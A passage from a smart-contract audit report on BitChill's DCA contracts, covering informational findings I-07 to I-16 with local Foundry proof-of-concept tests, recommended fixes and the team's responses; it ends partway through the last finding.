    assertApproxEqRel(c, 7.62e15, 0.001e18);
}

function _i09State(Claimant cl) internal view returns (uint256[4] memory v) {
    v[0] = dx.getAccumulatedRbtcBalance(alice);
    v[1] = dx.getAccumulatedRbtcBalance(bob);
    v[2] = dx.getAccumulatedRbtcBalance(fc);
    v[3] = _bal(WRBTC, address(dx)) - _i09Owed(cl);
}

function _i10(uint256 burn, address first, address second)
    internal
    returns (uint256 got1, uint256 got2, uint256 owed2)
{
    uint64 aId = _create(alice, USDT0, 1000e6, 100e6, 0);
    uint64 bId = _create(bob, USDT0, 1000e6, 100e6, 0);
    if (burn > 0) {
        vm.prank(IUsdt0(USDT0).oftContract());
        IUsdt0(USDT0).crosschainBurn(address(dx), burn);
    }
    (uint64 id1, uint64 id2) = (aId, bId);
    if (first == bob) (id1, id2) = (bId, aId);
    vm.prank(first);
    dca.withdrawToken(USDT0, id1, type(uint256).max);
    vm.prank(second);
    (bool ok,) = address(dca).call(abi.encodeCall(dca.withdrawToken, (USDT0, id2, type(uint256).max)));
    if (!ok) {
        uint256 left = _bal(USDT0, address(dx));
        vm.prank(second);
        dca.withdrawToken(USDT0, id2, left);
    }
    return (_bal(USDT0, first), _bal(USDT0, second), dca.getDcaSchedule(USDT0, id2).tokenBalance);
}
```

## Team Response

Fixed.

Accepted as conditional hardening. The proof of concept introduces an owner-approved intermediate token with a callback. That callback reaches a cooperating contract with an existing rBTC claim on the same handler. The contract withdraws its own claim during another purchase, which distorts the output measurement. It cannot withdraw an unrelated user's claim.

We have not identified this callback in the supported release paths, so we do not see this as a required fix for those paths. Nevertheless, the existing transient guard costs approximately 300 gas per batch entry call, so we added it as additional protection, including for future integrations.

Fixed in `3fc3e4b9` and `1e2a8be9` (PR #201). `batchBuyRbtc` and `batchBuyRbtcAcrossHandlers` are now `nonReentrant`; `PurchaseReentrancyTest` covers the reported callback scenario. The callback tests, invariant 6 and the audit guide are updated.

# [I-07] LendingHandler's purchase-path clamp emits no event, while the same clamp on the withdraw path emits WithdrawalAmountAdjusted

## Severity

Informational

## Location

`LendingHandler.sol#L196-L213`, `LendingHandler.sol#L169-L172`

## Summary

When a buyer's lending shares are worth less than their purchase row, `LendingHandler._batchRetrieveStablecoin` clamps the row to the share value and spends all of the buyer's shares, but emits no event for the clamp. `_withdrawToken` emits `LendingHandler__WithdrawalAmountAdjusted` for exactly the same condition. `DcaManager` has already debited the full nominal amount from the schedule, so the part of the row that is not funded leaves the ledger on the purchase path with no announcement.

## Description

```solidity
// src/LendingHandler.sol:169-172  (withdraw path: announced)
if (totalStablecoinInLending < withdrawalAmount) {
    emit LendingHandler__WithdrawalAmountAdjusted(user, withdrawalAmount, totalStablecoinInLending);
    withdrawalAmount = totalStablecoinInLending;
}
```

```solidity
// src/LendingHandler.sol:196-209  (purchase path: silent)
for (uint256 i; i < purchaseCount; ++i) {
    uint256 sharesToRedeem = _stablecoinToShares(purchaseAmounts[i], exchangeRate);
    uint256 userShares = s_shares[users[i]];
    if (sharesToRedeem > userShares) {
        purchaseAmounts[i] = _sharesToStablecoin(userShares, exchangeRate);   // :200 clamp
        if (purchaseAmounts[i] == 0) {
            revert LendingHandler__ZeroShareValue(users[i], sharesToRedeem, userShares);
        }
        sharesToRedeem = userShares;                                           // :204 all shares spent
    }
    unchecked {
        _setUserShares(users[i], userShares, userShares - sharesToRedeem);     // :207
    }
    totalSharesToRedeem += sharesToRedeem;
    ...
}
```

On the purchase path `DcaManager` debits the nominal amount before the handler runs: `tokenBalance -= purchaseAmount` (`DcaManager.sol:596`) and `TokenBalanceUpdated` carries the post-debit balance (`:600`). The handler then funds the row at `purchaseAmounts[i]`, which can be lower after the clamp. The difference between the nominal amount and the funded amount appears in no event.

The repository documents the behaviour itself: a row whose buyer has fewer shares "consumes those shares and reduces its funding weight to their stablecoin value", and "nominal principal can still exceed share value by rounding dust" (`AUDIT_GUIDE.md:256-259`); a lending loss is expected to be possible (`AUDIT_GUIDE.md:191`, `:218`, `:261`). The point here is the announcement, not the clamp. The comment at `LendingHandler.sol:210-213` lists the events that are deliberately emitted on this path (`UserSharesUpdated`, and one measured `SharesRedeemedBatch`) and does not mention the clamp. `ILendingHandler.sol:41-44` documents `WithdrawalAmountAdjusted` as "A withdrawal was clamped", and nothing provides a purchase counterpart.

The clamp is not completely invisible. It leaves `UserSharesUpdated(user, x, 0)` and a `RbtcBought.amountSpent` that is below the row's nominal amount, so a consumer can infer it by joining those with the `TokenBalanceUpdated` debit across two contracts. No single event labels it.

## Impact

Small and constrained: an accounting-visibility gap on the purchase path, with no custody or cross-user effect. The burn equals the sum of the per-row debits, and no other buyer funds the shortfall. The buyer's own row is the only thing affected.

- **Live-like index (executed):** with the index at `1.5e27 + 1`, after a 1-wei withdrawal a row of 25 ether is funded at 24.999999999999999999 ether. The buyer's shares go to 0, `WithdrawalAmountAdjusted` is emitted 0 times, and the batch emits exactly one `SharesRedeemedBatch`. The gap is 1 wei.
- **Larger gap (mock index drop of 10%):** a row of 100 ether is funded at 90 ether. The withdraw path emits `WithdrawalAmountAdjusted` once for the same loss, and the purchase path emits it 0 times. This is a construct on the repository's mock aToken to show the asymmetry.

Anyone reconciling a schedule's debits against what each purchase actually spent, such as an indexer, a monitoring bot or a front end, sees an unexplained shortfall on the purchase path that the withdraw path would have labelled.

## Proof of concept

**Environment.** Foundry (tested with `forge 1.2.3-stable`), solc 0.8.36 from the repository's `foundry.toml`. Fully local: no fork, no RPC and no environment variables. Use audit commit `c53ca0e` of `BitChillRSK/dca-contracts` and run `git submodule update --init --recursive` first (`lib/openzeppelin-contracts` is a submodule). Save the code block below as `test/poc/_val_F_LendingHandler_01.t.sol` (create `test/poc/` if needed) and run from the repository root:

```bash
forge test --match-path "test/poc/_val_F_LendingHandler_01.t.sol" -vvv
```

**What it runs against.** The real `LayerBankDocHandlerMoc` (on the `LendingHandler` base), with the repository's mocks for LayerBank, the stablecoin and Money on Chain. It is a handler-level test: the test contract plays `DcaManager`, which is the handler's immutable manager.

**Tests.**

- `test_val_FLH01_purchaseClampDustIsSilent`: two buyers deposit, and a 1-wei withdrawal leaves one of them just short of a 25-ether row. A batch purchase clamps that row. It asserts the buyer's shares are 0, `amountSpent` is below the nominal amount, no `WithdrawalAmountAdjusted` is emitted, exactly one `SharesRedeemedBatch` is emitted, and `UserSharesUpdated(user, x, 0)` is the only trace.
- `test_val_FLH01_indexLossPurchaseSilentWithdrawAnnounced`: after the same 10% index drop, the withdraw path emits `WithdrawalAmountAdjusted` once, and a snapshot revert then shows the purchase path emits none while funding the row at 90 of 100.

**PoC code (`test/poc/_val_F_LendingHandler_01.t.sol`).**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

// Probe for F-LendingHandler-01: the purchase-path clamp in
// LendingHandler._batchRetrieveStablecoin emits no counterpart to the withdraw-path
// WithdrawalAmountAdjusted. Handler-level: this contract plays DcaManager.

import {Test, Vm} from "forge-std/Test.sol";
import {LayerBankDocHandlerMoc} from "src/layerbank/LayerBankDocHandlerMoc.sol";
import {IPurchaseFees} from "src/interfaces/IPurchaseFees.sol";
import {MockStablecoin} from "test/mocks/MockStablecoin.sol";
import {MockLayerBankAToken, MockLayerBankPool} from "test/mocks/MockLayerBank.sol";
import {MockMocProxy} from "test/mocks/MockMocProxy.sol";

contract ValFLendingHandler01 is Test {
    uint256 internal constant RAY = 1e27;
    MockStablecoin internal doc;
    MockLayerBankAToken internal aToken;
    MockLayerBankPool internal pool;
    MockMocProxy internal moc;
    LayerBankDocHandlerMoc internal handler;
    address internal A = address(0xA1);
    address internal B = address(0xB1);
    address internal FEE = address(0xFEE);

    bytes32 internal constant ADJ_SIG = keccak256("LendingHandler__WithdrawalAmountAdjusted(address,uint256,uint256)");
    bytes32 internal constant USER_SHARES_SIG = keccak256("LendingHandler__UserSharesUpdated(address,uint256,uint256)");
    bytes32 internal constant BATCH_SIG = keccak256("LendingHandler__SharesRedeemedBatch(uint256,uint256)");
    bytes32 internal constant BOUGHT_SIG = keccak256("PurchaseRbtc__RbtcBought(address,address,uint256,uint64,uint256)");

    function setUp() public {
        doc = new MockStablecoin(address(this));
        aToken = new MockLayerBankAToken(address(doc));
        pool = new MockLayerBankPool(aToken);
        aToken.setPool(address(pool));
        moc = new MockMocProxy(address(doc));
        vm.deal(address(moc), 1_000_000 ether);
        handler = new LayerBankDocHandlerMoc(
            address(this),
            address(doc),
            address(aToken),
            FEE,
            address(moc),
            IPurchaseFees.FeeSettings({minFeeRate: 20, maxFeeRate: 100, feePurchaseLowerBound: 250 ether}),
            address(this)
        );
        vm.prank(address(handler));
        doc.approve(address(moc), type(uint256).max);
        address[2] memory us = [A, B];
        for (uint256 i; i < 2; ++i) {
            doc.mint(us[i], 1e30);
            vm.prank(us[i]);
            doc.approve(address(handler), type(uint256).max);
        }
    }

    struct Seen {
        uint256 adjusted; // WithdrawalAmountAdjusted count
        uint256 userSharesUpdated;
        uint256 batch;
        uint256 handlerEvents; // all events emitted by the handler
        uint256 spentA;
        uint256 lastNewSharesA;
    }

    function _scan(Vm.Log[] memory logs) internal view returns (Seen memory s) {
        for (uint256 i; i < logs.length; ++i) {
            if (logs[i].emitter != address(handler)) continue;
            ++s.handlerEvents;
            bytes32 t = logs[i].topics[0];
            if (t == ADJ_SIG) ++s.adjusted;
            else if (t == USER_SHARES_SIG) {
                ++s.userSharesUpdated;
                address u = address(uint160(uint256(logs[i].topics[1])));
                if (u == A) (, s.lastNewSharesA) = abi.decode(logs[i].data, (uint256, uint256));
            } else if (t == BATCH_SIG) ++s.batch;
            else if (t == BOUGHT_SIG && address(uint160(uint256(logs[i].topics[1]))) == A) {
                (, uint256 spent) = abi.decode(logs[i].data, (uint256, uint256));
                s.spentA += spent;
            }
        }
    }

    /// Purchase-path clamp (rounding dust, the live-like case): no adjustment event is emitted.
    function test_val_FLH01_purchaseClampDustIsSilent() public {
        aToken.setNormalizedIncome(1.5e27 + 1, true);
        handler.depositToken(A, 25 ether);
        handler.depositToken(B, 1000 ether);
        handler.withdrawToken(A, 1); // drift A below its nominal by one share
        address[] memory buyers = new address[](2);
        buyers[0] = A;
        buyers[1] = B;
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = 25 ether;
        amounts[1] = 25 ether;
        uint64[] memory ids = new uint64[](2);
        ids[0] = 1;
        ids[1] = 2;
        vm.recordLogs();
        handler.batchBuyRbtc(buyers, ids, amounts, 0, 0);
        Seen memory s = _scan(vm.getRecordedLogs());
        emit log_named_uint("A shares after (clamped row spends all)", handler.getUserShares(A));
        emit log_named_uint("A amountSpent (RbtcBought)", s.spentA);
        emit log_named_uint("A nominal", amounts[0]);
        emit log_named_uint("WithdrawalAmountAdjusted count", s.adjusted);
        emit log_named_uint("UserSharesUpdated count", s.userSharesUpdated);
        assertEq(handler.getUserShares(A), 0, "row was clamped: buyer's shares fully spent");
        assertLt(s.spentA, amounts[0], "row funded below nominal");
        assertEq(s.adjusted, 0, "no adjustment event on the purchase path");
        assertEq(s.batch, 1, "only the batch redeem total is emitted");
        assertEq(s.lastNewSharesA, 0, "indirect trace: UserSharesUpdated(A, x, 0)");
    }

    /// Same clamp at a larger gap, from a 10% index drop on the mock:
    /// the purchase path stays silent while the withdraw path announces the identical clamp.
    function test_val_FLH01_indexLossPurchaseSilentWithdrawAnnounced() public {
        aToken.setNormalizedIncome(1.5e27, true);
        handler.depositToken(A, 100 ether);
        handler.depositToken(B, 1000 ether);
        uint256 snap = vm.snapshot();

        // Withdraw path after a 10% index loss: announced.
        aToken.setNormalizedIncome(1.35e27, true);
        vm.recordLogs();
        handler.withdrawToken(A, 100 ether);
        Seen memory w = _scan(vm.getRecordedLogs());
        assertEq(w.adjusted, 1, "withdraw-path clamp is announced");

        vm.revertTo(snap);

        // Purchase path after the same loss: silent.
        aToken.setNormalizedIncome(1.35e27, true);
        address[] memory buyers = new address[](1);
        buyers[0] = A;
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 100 ether;
        uint64[] memory ids = new uint64[](1);
        ids[0] = 1;
        vm.recordLogs();
        handler.batchBuyRbtc(buyers, ids, amounts, 0, 0);
        Seen memory p = _scan(vm.getRecordedLogs());
        emit log_named_uint("nominal", amounts[0]);
        emit log_named_uint("A amountSpent", p.spentA);
        emit log_named_uint("gap (nominal - spent)", amounts[0] - p.spentA);
        emit log_named_uint("purchase-path WithdrawalAmountAdjusted", p.adjusted);
        assertEq(p.adjusted, 0, "purchase-path clamp is silent");
        assertLt(p.spentA, amounts[0], "row funded below nominal");
        assertEq(handler.getUserShares(A), 0);
    }
}
```

## Recommendation

Emit a purchase-path counterpart in the clamp branch, after the zero-value check so a reverted row emits nothing, and declare the event next to `WithdrawalAmountAdjusted`:

```diff
 // ILendingHandler.sol
+    /// @notice A purchase row was clamped to the buyer's share-backed stablecoin.
+    event LendingHandler__PurchaseAmountAdjusted(address indexed user, uint256 originalAmount, uint256 adjustedAmount);
```

```diff
 // LendingHandler.sol, _batchRetrieveStablecoin
             if (sharesToRedeem > userShares) {
+                uint256 requestedAmount = purchaseAmounts[i];
                 purchaseAmounts[i] = _sharesToStablecoin(userShares, exchangeRate);
                 if (purchaseAmounts[i] == 0) {
                     revert LendingHandler__ZeroShareValue(users[i], sharesToRedeem, userShares);
                 }
+                emit LendingHandler__PurchaseAmountAdjusted(users[i], requestedAmount, purchaseAmounts[i]);
                 sharesToRedeem = userShares;
             }
```

The handler does not receive the schedule id in this function, so the event carries the user, as the withdraw-path event does. If a new event is not wanted, state in the comment at `LendingHandler.sol:210-213` that the clamp is signalled only indirectly, by zeroed shares and an `amountSpent` below the nominal amount.

## Team Response

Fixed.

The observability difference is valid; we consider it Informational. The clamp spends the affected buyer's own shares. It does not use another buyer's shares to fund the shortfall.

The nominal schedule debit remains visible through `TokenBalanceUpdated`. The purchase reports actual allocated spending through `RbtcBought.amountSpent`, alongside the user's share updates and measured batch redemption. The absence of a dedicated clamp event does not make those facts unavailable.

While the venue's income index remains non-decreasing, these clamps primarily absorb rounding. Reserve bad debt does not by itself lower the indexed share value used by the clamps. Cash shortages can instead cause redemptions to revert. If a future implementation reduces the index, the clamps could reflect a larger shortfall. We do not rely on clamp events to detect venue failures.

Fixed for consistency: `LendingHandler__WithdrawalAmountAdjusted` was removed in `01f82679` (PR #199), so neither clamp has a dedicated event. Positive payouts still emit their measured-payout events (`TokenHandler__TokenWithdrawn` and `LendingHandler__SharesRedeemed`); a zero-cash principal withdrawal can emit only the manager's `TokenBalanceUpdated`. The purchase-path comment that explains this event interpretation is in `f530de4f` (PR #202).

# [I-08] `withdrawLendingShares` re-checks the owner of ids that are already the caller's own

## Severity

Informational

## Location

`DcaManager.sol#L340-L348`

## Summary

The loop in `withdrawLendingShares` calls the owner check for every id in the caller's own list. The check cannot fail on this path and costs one extra cold SLOAD per schedule.

## Description

The loop (`DcaManager.sol:340-348`) walks `s_scheduleIds[msg.sender][token]` and calls `_callersSchedule` (:344, :617-622), which loads slot 1 of the schedule (`user` + `purchaseAmount`) only to compare `user` with `msg.sender`. The list is written only by the push in `createDcaSchedule` (:159) and the swap-pop in `_removeScheduleId` (:629-640), so every id in it is the caller's. The loop body needs only slot 0 (`tokenBalance`, `routeIndex`). The sibling loop `_lockedPrincipal` (:778-794) reads the schedule directly. Routing every mutator through one owner check is a deliberate rule (`AUDIT_GUIDE.md:168`), so this is a trade-off, not an oversight.

## Impact

Gas only, on the caller's own exit. About 2,100 gas per schedule under the Ethereum cold-SLOAD price (EIP-2929), roughly 21,000 gas at the default cap of 10 schedules (arithmetic; Rootstock gas not measured).

## Recommendation

Read `s_dcaSchedules[token][scheduleId]` directly in this loop with a comment that the list is the caller's own, or keep the uniform check and accept the cost.

## Team Response

Fixed.

Accepted. The loop walks the caller's own id list, which only `createDcaSchedule` pushes to with `msg.sender`, so the ownership check cannot fail there.

Fixed in `01f82679` (PR #199): the loop reads the schedule directly, with a comment stating why, and invariant 8 is updated accordingly (I-11).

# [I-09] `topUpFromInterest` "preventing dust top-ups" only requires a multiple of `purchaseAmount` to be crossed

## Severity

Informational

## Location

`DcaManager.sol#L297-L302`

## Summary

The NatSpec says a top-up must fund at least one more purchase, "preventing dust top-ups". The code only checks that the credit crosses a multiple of `purchaseAmount`, so 1 wei passes when the balance is one wei below a multiple.

## Description

The rule is `newTokenBalance / purchaseAmount == tokenBalance / purchaseAmount` → revert (`DcaManager.sol:297-302`; NatSpec `IDcaManager.sol:334-335`). With balance `b` and amount `P`, a 1-wei credit passes when `b mod P == P - 1`. The owner reaches that residue with a 1-wei `withdrawToken` from a balance of `k*P`, then `topUpFromInterest(..., 1)` is accepted. An ordinary dust credit at a balance of exactly `k*P` is rejected.

## Impact

Wording only. A 1-wei move of the caller's own accrued interest into principal; the total claim is unchanged within rounding, and repeated cycles accumulate nothing (five cycles changed the total by 1 wei in total). No other user is affected.

## Recommendation

Reword the NatSpec and the code comment to "must cross a multiple of `purchaseAmount`", or add a real minimum credit next to the check.

## Team Response

Fixed.

Accepted as a wording correction. The rule requires the new balance to fund more whole purchases at the current purchase amount. A small credit can cross that boundary. We retain the rule.

Fixed in the documentation in `f530de4f` (PR #202): the claim that it enforces an absolute minimum credit is removed.

# [I-10] `DcaManagerAccessControl` constructor accepts a zero `dcaManager`

## Severity

Informational

## Location

`DcaManagerAccessControl.sol#L33-L35`

## Summary

The constructor stores `dcaManager` with no zero check, unlike the neighbouring constructors. A handler built with a zero manager is inert and cannot be admitted, so it fails closed.

## Description

`DcaManagerAccessControl.sol:33-35` sets `i_dcaManager = dcaManager`. The sibling constructors reject zero inputs: `StablecoinSource.sol:30`, `PurchaseFees.sol:42` and `:79`, `LayerBankHandler.sol:57`, and `DcaManager.sol:101-103`. With a zero manager every `onlyDcaManager` entry point reverts for every real caller, and `OperationsAdmin.assignHandler` cannot admit the handler: its call to `IDcaManager(dcaManager).i_operationsAdmin()` (`OperationsAdmin.sol:102-105`) has no contract to answer and reverts. A call from `address(0)` would pass the gate, but no transaction can originate there.

## Impact

None beyond a wasted deployment. The handler cannot be admitted, so it cannot hold user funds.

## Recommendation

Add `if (dcaManager == address(0)) revert DcaManagerAccessControl__ZeroDcaManager();` to the constructor.

## Team Response

Fixed.

Accepted. The zero-manager handler fails closed and cannot be assigned, but every sibling constructor rejects a zero address, so we added the same check here for consistency.

Fixed in `fc91d74b` (PR #200). A zero manager now reverts with `DcaManagerAccessControl__ZeroDcaManager()`.

# [I-11] `AGENTS.md` invariant 8 "one grep" rule returns non-zero hits

## Severity

Informational

## Location

`AGENTS.md#L81`

## Summary

Invariant 8 says "A reviewer's obligation is one grep: no mutator may read `s_dcaSchedules` directly." A literal grep returns 8 hits in `src/DcaManager.sol`, three of them on mutator paths. The ownership property holds at each, so this is a wording problem.

## Description

The rule is at `AGENTS.md:81` and repeated in `docs/relaunch/R64-batch-calldata-and-schedule-keying.md:308, 368-369`. The hits are `:47` (declaration), `:158` (create stores under a fresh nonce key), `:239` (delete, after the owner check at `:230`), `:432` and `:448` (getters), `:556` (the swapper purchase path, which the same invariant exempts), `:618` (`_callersSchedule`) and `:786` (`_lockedPrincipal`, a private view called by `topUpFromInterest` and `_withdrawInterest`). That leaves three hits to clear by hand: `:158`, `:239` and `:786`. "Read" is loose: `:158` is a write, `:239` a delete and `:786` a view helper.

## Impact

Documentation and reviewer process only. No funds, state or access are affected.

## Recommendation

Reword invariant 8 (and the matching R64 sentences) to say ownership of user-callable mutators is checked only in `_callersSchedule`, and list the other direct accesses: creation, deletion after the check, the `_lockedPrincipal` view, getters and the swapper purchase path.

## Team Response

Fixed.

Accepted. Fixed in `01f82679` (PR #199): the ownership property is stated precisely, and the permitted direct storage accesses are listed, including the `withdrawLendingShares` loop from I-08.

# [I-12] `s_scheduleIds` is documented as "enumeration only" but also drives accounting

## Severity

Informational

## Location

`DcaManager.sol#L49-L53`

## Summary

The NatSpec on `s_scheduleIds` and `AGENTS.md` invariant 8 call the list "enumeration only". It also decides how much of a lending position is interest and drives the share exit. "No purchase ever reads it" is true.

## Description

`DcaManager.sol:51` says "Enumeration only: purchases never read it", and `AGENTS.md:81` says only `getDcaSchedules` and the max-schedules bound read it. In the code, `_lockedPrincipal` (`:778-794`) walks the list to sum locked principal, and is called by `topUpFromInterest` (:288), `getAccruedInterest` (:476) and `_withdrawInterest` (:770). `withdrawLendingShares` (:340-348) walks it to zero the caller's route balances. The list cannot hold another user's id (pushed only with `msg.sender`, index-checked swap-pop), so the code is safe.

## Impact

Documentation and reviewer process only: a reviewer relying on the sentence could skip checking the list's integrity when reviewing the interest maths or the share exit.

## Recommendation

Describe the list as the caller's id index that backs `getDcaSchedules`, the max-schedules bound, `_lockedPrincipal` and the share exit, and keep "no purchase ever reads it".

## Team Response

Fixed.

Accepted. The list also supports locked-principal calculation and in-kind exits. Purchases still do not read that list.

Fixed in the documentation in `f530de4f` (PR #202): the description is corrected.

# [I-13] GL-08 says virtual shares equal the receipt balance "exactly", but a donation breaks it

## Severity

Informational

## Location

`PROPERTIES.md#L45`

## Summary

`PROPERTIES.md` GL-08 says the sum of virtual shares "equals exactly" a lending handler's receipt balance. Anyone can break that by sending receipt tokens to the handler. The code is fine, but the property is tagged SHOULD-HOLD, which the file's own legend treats as a confirmed bug if violated.

## Description

GL-08 is at `PROPERTIES.md:45`, the legend at `:17-18`, the check at `test/fizz/Properties.sol:109-116`, and `docs/relaunch/R119-in-kind-lending-exit.md:115-116` tightens the stateful invariant to equality. `Pool.supply(..., onBehalfOf = handler)` or `aToken.transfer(handler, x)` raises the handler's receipt balance without running handler code. Shares are credited only from the measured mint (`LendingHandler.sol:146-156`), so the donation is booked for nobody, the sum falls below the balance, and the "never exceeds" property GL-07 still holds. Redeems and exits compare balances before and after (`:365-374`, `:68-80`), so nothing is blocked or inflated. GL-02, GL-03, GL-05 and GL-06 already allow for donations, but GL-08 does not. The Fizz environment can donate stablecoin, ETH and an intermediate token only (`test/fizz/handlers/EnvironmentHandler.sol:75, 89, 101`), so the property is never falsified there.

## Impact

Spec and test-suite mismatch only. A campaign that donates a receipt token, or a monitor keyed on this equality, would report a non-bug. The donor loses value and no one else is affected.

## Recommendation

State GL-08 and the R119 criterion as "equal unless receipt tokens were sent to the handler outside a deposit" (GL-07 still bounds the sum), or add a receipt-token donation action to the Fizz environment and tag GL-08 `EXPLORATORY`.

## Team Response

Fixed.

Accepted as a property clarification. Booked shares must never exceed receipt shares held. Equality additionally assumes no unbooked surplus, including external receipt-token donations and the one-share forfeiture adopted for L-02.

Fixed in `01f82679` (PR #199): those conditions are stated rather than treating a surplus as insolvency.

# [I-14] `PurchaseUniswap` constructor depends on the optional EIP-20 `decimals()`

## Severity

Informational

## Location

`PurchaseUniswap.sol#L114`

## Summary

The constructor calls the stablecoin's `decimals()` with no fallback. EIP-20 marks it OPTIONAL and says other contracts "MUST NOT expect these values to be present". A token without it cannot be used with a Dex handler. It fails closed.

## Description

`PurchaseUniswap.sol:114` reads `IERC20Metadata(address(i_stablecoin)).decimals()` and uses it for the `> 18` check and the scale (`:115-118`, used at `:270-279`). It is the only token `decimals()` read in production code. A token that implements every required EIP-20 method but not this getter makes the constructor revert with empty data, and no handler is deployed. The design is deliberate (`docs/relaunch/R43-dex-path-review.md:98-102`), and the NatSpec documents the `> 18` revert (`IPurchaseUniswap.sol:12-15`) but not the `decimals()` requirement.

## Impact

Deploy-time only, and only for a hypothetical token; nothing is deployed and no funds are involved.

## Recommendation

Keep the fail-closed behaviour and add a clause to the NatSpec at `IPurchaseUniswap.sol:12-15`: the stablecoin must implement the optional EIP-20 `decimals()`, and the constructor reverts otherwise.

## Team Response

Fixed.

Accepted as a documented integration requirement. The Dex stablecoin must implement `decimals()` and report no more than 18 decimals. We retain the fail-closed constructor behavior.

Fixed in the documentation in `f530de4f` (PR #202).

# [I-15] `setDepositsPaused` NatSpec says positions "can always be withdrawn"; a protected window refuses it

## Severity

Informational

## Location

`OperationsAdmin.sol#L114-L116`, `DcaManager.sol#L370-L381`, `DcaManager.sol#L513-L518`

## Summary

The `@dev` of `setDepositsPaused` says existing positions "can always be withdrawn". Each protected window refuses `withdrawToken`, `withdrawTokenAndInterest`, `withdrawAllAccumulatedInterest`, `withdrawLendingShares` and `deleteDcaSchedule` for five blocks, including a window opened by an honest swapper. The client's own documents state the narrower guarantee: `PROPERTIES.md#L160` (SP-58) says "Outside a live window, an owner can always withdraw", and `AUDIT_GUIDE.md#L249-L251` lists withdrawals among the calls a window blocks. Among the 17 in-scope files, this `@dev` is the only place that says withdrawals work "always".

## Description

```solidity
// OperationsAdmin.sol:114-116
     * @dev Deposits are the only user action this registry can stop. It is a circuit breaker
     *      for one lending market going bad, not a protocol pause: existing positions keep
     *      purchasing and can always be withdrawn, and every other `(token, routeIndex)` pair is
```

`activateProtectedPurchaseWindow` sets `s_userMutationsAllowedFromBlock = block.number + PROTECTED_PURCHASE_WINDOW_BLOCKS` (`DcaManager.sol#L370-L381`, constant 5 at `#L34`). Every call behind `whenUserMutationsAllowed` then reverts with `DcaManager__UserMutationsLocked` while `block.number < s_userMutationsAllowedFromBlock` (`DcaManager.sol#L513-L518`). The modifier is on eight user calls (`DcaManager.sol#L185`, `#L200`, `#L214`, `#L227`, `#L254`, `#L268`, `#L313`, `#L335`), which include every stablecoin, interest and lending-share withdrawal. Accumulated-rBTC withdrawals are not guarded (`AGENTS.md#L85`).

Windows can also be chained, which extends the refusal; that case is accepted for a leaked swapper key (`AUDIT_GUIDE.md#L133-L140`) and its unlock-block race is L-06. This issue does not depend on it: one window from an honest swapper is enough to make "always" false.

## Impact

No on-chain effect. An integrator who reads the verified `OperationsAdmin` source expects a withdrawal to succeed in any block. Inside a window it reverts for five blocks.

## Likelihood

Not applicable (documentation).

## Proof of concept

The repo's own test shows the refusal. `testEveryBatchInvalidatingUserMutationIsLockedThroughFourthFollowingBlock` (`test/unit/ProtectedPurchaseWindowTest.t.sol#L53-L97`) activates one window and asserts that `withdrawToken`, `withdrawTokenAndInterest`, `withdrawAllAccumulatedInterest`, `withdrawLendingShares` and `deleteDcaSchedule` revert with `DcaManager__UserMutationsLocked` through block `N + 4`:

```solidity
FOUNDRY_OPTIMIZER=false SWAP_TYPE=dexSwaps LENDING_PROTOCOL=none EXPECTED_LENDING_PROTOCOL=none STABLECOIN_TYPE=USDRIF \
  forge test --match-test testEveryBatchInvalidatingUserMutationIsLockedThroughFourthFollowingBlock -vv
```

```text
[PASS] testEveryBatchInvalidatingUserMutationIsLockedThroughFourthFollowingBlock() (gas: 165213)
Suite result: ok. 1 passed; 0 failed; 0 skipped
```

## Recommendation

In `OperationsAdmin.sol#L116`, change "can always be withdrawn" to "stay withdrawable while deposits are paused (a protected purchase window still blocks withdrawals for its five blocks)".

## Team Response

Fixed.

Accepted as a documentation correction. Pausing deposits does not itself stop existing positions from purchasing or exiting. It does not override a protected purchase window or an external venue's refusal. No executable behavior change is planned.

Fixed in `f530de4f` and `5e97a268` (PR #202). "Can always be withdrawn" is gone. The `setDepositsPaused` NatSpec now says the pause covers one `(token, routeIndex)` pair and blocks only schedule creation and deposits. A protected window can block edits, deletion and withdrawals. External venues can block purchases and exits.

# [I-16] Dex floor NatSpec says "two transactions"; one Safe transaction lowers the floor to 0

## Severity

Informational

## Location

`PurchaseUniswap.sol#L353-L357`, `PurchaseUniswap.sol#L163-L176`

## Summary

The NatSpec of `_validateSlippageSettings` says lowering the floor past the safety check "takes two transactions". It takes two calls, which a contract owner such as the intended Safe (`AUDIT_GUIDE.md#L114`) can send in one transaction, so the floor goes from 97% to 0 at once.

## Description

```solidity
// PurchaseUniswap.sol:353-357
    /**
     * @dev Both arguments are 1e18-scaled fractions. Neither may exceed 100%, and the swap-time floor
     *      cannot sit below the safety check, so lowering the floor percentage past what governance
     *      pre-approved takes two transactions. Used by the constructor and both owner setters.
     */
```

`setAmountOutMinimumSafetyCheck` accepts any value from 0 up to the live floor, with no delay (`PurchaseUniswap.sol#L170-L176`), and `setAmountOutMinimumPercent` accepts any value from the safety check up to 100% (`#L163-L167`). A Safe batching `setAmountOutMinimumSafetyCheck(0)` and `setAmountOutMinimumPercent(0)` lowers the oracle floor to 0 in one transaction.

R56 defines the safety check as the answer to "How far may the owner ever widen that in one transaction?", the step "a compromised or mistaken Safe must not be able to cross alone" (`docs/relaunch/R56-dex-oracle-floor-is-safety-check.md#L74-L76`). It says the same twice more: widening past 95% "keeps the two-transaction speed bump" (`#L60-L62`), and "the 95% wall still bounds how far one owner transaction can widen it" (`#L79-L81`). The guide's wording is the accurate one: the safety check "stops a single percentage change from widening the floor" (`AUDIT_GUIDE.md#L129`). Owner floor decisions within the setter bounds are accepted (`AUDIT_GUIDE.md#L126-L128`); this issue is about the wording only.

An earlier review raised both sides of this. BitChill accepted that the Dex parameters are single-step owner actions under governance trust, and when `setMocOracle` was shown to sit outside the "one-transaction wall", BitChill qualified this NatSpec instead of changing code. A batched owner transaction is a second way past the same wall, and the NatSpec was not qualified for it.

## Impact

No on-chain effect beyond accepted owner trust. Safe signers who read "two transactions" expect the wall to need two separate Safe executions, each proposed and signed on its own. One batched execution, signed once, crosses it.

## Likelihood

Not applicable (documentation).

## Proof of concept

Save `FloorWallOneTransaction.t.sol` (below) under `test/poc/` and run on a Dex lane:

```solidity
FOUNDRY_OPTIMIZER=false SWAP_TYPE=dexSwaps LENDING_PROTOCOL=none EXPECTED_LENDING_PROTOCOL=none STABLECOIN_TYPE=USDRIF \
  forge test --match-path test/poc/FloorWallOneTransaction.t.sol -vv
```

```text
[PASS] test_contractOwnerCollapsesFloorInOneTransaction() (gas: 236488)
Suite result: ok. 1 passed; 0 failed; 0 skipped
```

On MoC lanes the suite reports `[SKIP]`.

